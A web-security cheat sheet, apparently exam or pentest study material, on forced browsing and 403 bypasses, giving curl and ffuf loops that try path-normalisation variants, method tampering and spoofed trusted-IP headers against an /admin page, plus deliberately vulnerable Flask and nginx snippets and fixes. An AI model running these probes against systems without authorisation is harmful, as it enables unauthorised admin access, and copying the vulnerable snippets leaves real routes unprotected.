# Forced browsing & 403 bypasses

**Signs**: admin/manager/internal pages exist (found via fuzzing, JS, nav menus) but aren't linked
for you, or return 403/401/302→login.

## 1. Just request it
Many apps only hide the *link*: `curl -s -b <your cookie> $T/admin`.

## 2. 403 bypass tricks (path normalisation mismatches)
```bash
for p in '/admin' '/admin/' '/Admin' '/ADMIN' '//admin' '/./admin' '/admin/.' '/admin..;/' \
         '/%2fadmin' '/admin%20' '/admin%09' '/admin.json' '/admin?' '/admin#' '/;/admin' '/admin;'; do
  echo "$(curl -s -o /dev/null -w '%{http_code}' "$T$p") $p"; done
```
Headers: `X-Original-URL: /admin`, `X-Rewrite-URL: /admin`, `X-Forwarded-For: 127.0.0.1`
→ [trusted-headers](../03-auth/trusted-headers.md).

## 3. Method tampering
```bash
for m in GET POST PUT PATCH DELETE OPTIONS HEAD TRACE; do
  echo "$m $(curl -s -o /dev/null -w '%{http_code}' -X $m $T/admin)"; done
curl -s -X POST -H 'X-HTTP-Method-Override: GET' $T/admin
```

## 4. Skip steps
Multi-step flows (checkout, MFA, wizard): call the final step directly.

Script: `python scripts/recon/bypass_403.py $T/admin`

With standard tools (the curl loops above already are the attack; these scale them up):
```bash
ffuf -u $T/admin -X FUZZ -w wordlists/fuzz/http-methods.txt -mc all          # every method
ffuf -u $T/admin -H 'FUZZ: 127.0.0.1' -w wordlists/web/ip-headers.txt -mc all  # every trusted-IP header
curl -s -H 'X-Original-URL: /admin' $T/                                       # ask for / , proxy routes to /admin
```
Look for the line whose status/size differs from the 403. **Burp**: the "403 Bypasser" extension
(BApp Store) tries the path and header tricks on any request you right-click.

## Why it happens
The app **hides links** instead of checking permissions: the admin page exists and works for anyone
who types its URL. 403 bypasses happen when the proxy/WAF checks the path differently from the app
(`/admin` blocked, `/admin/` or `/%2fadmin` or `/ADMIN` not).
```python
@app.get("/admin")
def admin(): return render("admin.html")     # no @login_required / role check — only the menu link is hidden
```
```nginx
location = /admin { deny all; }            # exact match → /admin/ and /Admin slip through to the app
```

## Fix
- Authorization check **in the app on every route** (deny by default, decorator/middleware).
- Do access control in one layer that sees the normalized path; don't rely on proxy path rules.

**Explain it (exam)**: "Forced browsing / missing authorization (CWE-425/CWE-862): `/admin` is only
unlinked, not protected (or the proxy's path rule is bypassed with `/admin/`). Fix: server-side
authorization on every endpoint, deny by default."
